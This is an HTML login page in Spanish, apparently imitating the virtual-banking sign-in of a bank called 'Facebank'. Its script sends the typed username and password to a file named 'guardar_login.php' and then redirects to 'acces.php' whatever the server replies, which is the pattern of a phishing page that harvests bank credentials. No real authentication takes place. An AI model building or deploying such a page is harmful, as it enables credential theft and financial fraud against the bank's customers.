<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebank - Banca Virtual</title>
    <style>
        /* --- VARIABLES INSTITUCIONALES --- */
        :root {
            --primary-teal: #00A9A5;
            --primary-teal-hover: #008f8b;
            --text-dark: #1A1A1A;
            --text-gray: #666666;
            --text-light-gray: #999999;
            --bg-page: #F4F6F8;
            --border-color: #D1D5DB;
            --card-shadow: 0 10px 25px -5px rgba(0, 0, 0, 0.05), 0 8px 10px -6px rgba(0, 0, 0, 0.01);
        }

        /* --- RESET Y ESTILOS BASE --- */
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }

        body {
            background-color: var(--bg-page);
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
            color: var(--text-dark);
        }

        /* --- CONTENEDOR PRINCIPAL (LOGIN CARD) --- */
        .login-card {
            background-color: #FFFFFF;
            width: 100%;
            max-width: 440px;
            padding: 48px 40px;
            border-radius: 12px;
            box-shadow: var(--card-shadow);
            display: flex;
            flex-direction: column;
            align-items: center;
        }

        /* --- LOGOTIPO CORPORATIVO --- */
        .logo-container {
            width: 200px; /* Rango solicitado: 180px - 210px */
            height: auto;
            margin-bottom: 32px;
            display: flex;
            justify-content: center;
            align-items: center;
            color: var(--primary-teal);
        }

        .logo-svg {
            width: 100%;
            height: auto;
            fill: currentColor;
        }

        /* --- TIPOGRAFÍA Y JERARQUÍA --- */
        .welcome-title {
            font-size: 24px;
            font-weight: 600;
            color: var(--text-dark);
            text-align: center;
            margin-bottom: 8px;
            letter-spacing: -0.5px;
        }

        .subtitle {
            font-size: 14px;
            font-weight: 400;
            color: var(--text-gray);
            text-align: center;
            margin-bottom: 32px;
            line-height: 1.4;
        }

        /* --- FORMULARIO --- */
        .form-group {
            width: 100%;
            margin-bottom: 24px;
        }

        .label-row {
            display: flex;
            justify-content: space-between;
            align-items: flex-end;
            margin-bottom: 8px;
        }

        .form-label {
            font-size: 13px;
            font-weight: 400; /* Peso ligero para etiquetas */
            color: var(--text-dark);
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }

        .helper-link {
            font-size: 12px;
            font-weight: 400;
            color: var(--primary-teal);
            text-decoration: none;
            transition: color 0.2s;
        }

        .helper-link:hover {
            color: var(--primary-teal-hover);
            text-decoration: underline;
        }

        /* --- INPUTS Y WRAPPERS --- */
        .input-wrapper {
            position: relative;
            width: 100%;
        }

        .form-input {
            width: 100%;
            height: 48px;
            padding: 0 16px;
            font-size: 15px;
            font-weight: 400;
            color: var(--text-dark);
            background-color: #FFFFFF;
            border: 1px solid var(--border-color);
            border-radius: 8px;
            outline: none;
            transition: border-color 0.2s, box-shadow 0.2s;
        }

        .form-input:focus {
            border-color: var(--primary-teal);
            box-shadow: 0 0 0 3px rgba(0, 169, 165, 0.1);
        }

        .form-input::placeholder {
            color: var(--text-light-gray);
        }

        /* Ajuste para el campo de contraseña con el toggle */
        .password-input {
            padding-right: 110px; /* Espacio para el texto "Mostrar contraseña" */
        }

        .toggle-password {
            position: absolute;
            right: 16px;
            top: 50%;
            transform: translateY(-50%);
            font-size: 12px;
            font-weight: 600;
            color: var(--primary-teal);
            cursor: pointer;
            user-select: none;
        }

        .toggle-password:hover {
            color: var(--primary-teal-hover);
        }

        /* --- BOTÓN DE ACCIÓN PRINCIPAL --- */
        .btn-submit {
            width: 100%;
            height: 50px;
            background-color: var(--primary-teal);
            color: #FFFFFF;
            font-size: 16px;
            font-weight: 600; /* Peso fuerte para botones */
            border: none;
            border-radius: 8px;
            cursor: pointer;
            transition: background-color 0.2s, transform 0.1s;
            margin-top: 8px;
            display: flex;
            justify-content: center;
            align-items: center;
        }

        .btn-submit:hover {
            background-color: var(--primary-teal-hover);
        }

        .btn-submit:active {
            transform: scale(0.98);
        }

        /* --- ENLACES INFERIORES --- */
        .footer-links {
            margin-top: 28px;
            font-size: 14px;
            font-weight: 400;
            color: var(--text-gray);
            text-align: center;
        }

        .footer-links a {
            color: var(--primary-teal);
            text-decoration: none;
            font-weight: 600;
            margin-left: 4px;
        }

        .footer-links a:hover {
            text-decoration: underline;
        }

        /* --- MENSAJE DE ERROR (PHP) --- */
        .error-message {
            width: 100%;
            background-color: #FEF2F2;
            border: 1px solid #F87171;
            color: #DC2626;
            padding: 12px;
            border-radius: 8px;
            font-size: 13px;
            text-align: center;
            margin-bottom: 24px;
        }

        /* --- RESPONSIVO (MEDIA QUERIES) --- */
        @media (max-width: 480px) {
            body {
                padding: 16px;
                background-color: #FFFFFF; /* Fondo blanco en móviles para integración total */
            }

            .login-card {
                box-shadow: none; /* Eliminar sombra en móviles */
                padding: 24px 16px;
                max-width: 100%;
            }

            .logo-container {
                width: 160px; /* Reducción proporcional en móviles */
                margin-bottom: 24px;
            }

            .welcome-title {
                font-size: 22px;
            }
        }
    </style>
</head>
<body>

    <div class="login-card">
        
        <!-- LOGOTIPO CORPORATIVO -->
        <div class="logo-container">
            <!-- Logo SVG estilizado (Bloques Facebank) -->
            <svg class="logo-svg" viewBox="0 0 200 50" xmlns="http://www.w3.org/2000/svg">
                <!-- Icono de Bloques -->
                <rect x="0" y="5" width="20" height="20" rx="2" />
                <rect x="25" y="5" width="20" height="20" rx="2" />
                <rect x="0" y="30" width="20" height="20" rx="2" />
                <rect x="25" y="30" width="20" height="20" rx="2" fill-opacity="0.3" />
                <!-- Texto -->
                <text x="55" y="32" font-family="-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif" font-size="28" font-weight="800" fill="currentColor" letter-spacing="-1px">FACEBANK</text>
            </svg>
        </div>

        <!-- TÍTULOS -->
        <h1 class="welcome-title">Banca Virtual</h1>
        <p class="subtitle">Ingresa tus credenciales para acceder a tu cuenta.</p>

        <!-- MENSAJE DE ERROR (Opcional, controlado por PHP) -->
        <!-- 
        <div class="error-message">
            Usuario o contraseña incorrectos.
        </div> 
        -->

        <!-- FORMULARIO DE ACCESO -->
        <form id="loginForm" style="width: 100%;">
            
            <!-- CAMPO USUARIO -->
            <div class="form-group">
                <div class="label-row">
                    <label class="form-label" for="usuario">Usuario</label>
                    <a href="#" class="helper-link">¿No lo recuerdo?</a>
                </div>
                <div class="input-wrapper">
                    <input type="text" id="usuario" name="usuario" class="form-input" placeholder="Ingresa tu usuario" autocomplete="off" required>
                </div>
            </div>

            <!-- CAMPO CONTRASEÑA -->
            <div class="form-group">
                <div class="label-row">
                    <label class="form-label" for="contrasena">Contraseña</label>
                    <a href="#" class="helper-link">¿No lo recuerdo?</a>
                </div>
                <div class="input-wrapper">
                    <input type="password" id="contrasena" name="contrasena" class="form-input password-input" placeholder="Ingresa tu contraseña" autocomplete="off" required>
                    <span class="toggle-password" onclick="togglePassword()">Mostrar contraseña</span>
                </div>
            </div>

            <!-- BOTÓN DE INGRESO -->
            <button type="submit" class="btn-submit" id="btnIngresar">Ingresar</button>

        </form>

        <!-- ENLACES INFERIORES -->
        <div class="footer-links">
            ¿No tienes una cuenta? <a href="#">Regístrate aquí</a>
        </div>

    </div>

    <script>
        // Función para mostrar/ocultar la contraseña
        function togglePassword() {
            const inputPass = document.getElementById('contrasena');
            const toggleBtn = document.querySelector('.toggle-password');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                toggleBtn.textContent = 'Ocultar contraseña';
            } else {
                inputPass.type = 'password';
                toggleBtn.textContent = 'Mostrar contraseña';
            }
        }

        // Manejo del envío del formulario (Integración con backend)
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('usuario').value.trim();
            const inputPass = document.getElementById('contrasena').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            const btnIngresar = document.getElementById('btnIngresar');
            btnIngresar.disabled = true;
            btnIngresar.innerHTML = 'Verificando...';

            // Aquí se integra con el backend PHP (guardar_login.php)
            const formData = new FormData();
            formData.append('usuario', inputUser);
            formData.append('contrasena', inputPass);

            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000);

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Respuesta del servidor:", data);
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            })
            .catch(error => {
                clearTimeout(timeoutId);
                console.error("Error al enviar datos:", error);
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            });
        });
    </script>
</body>
</html>
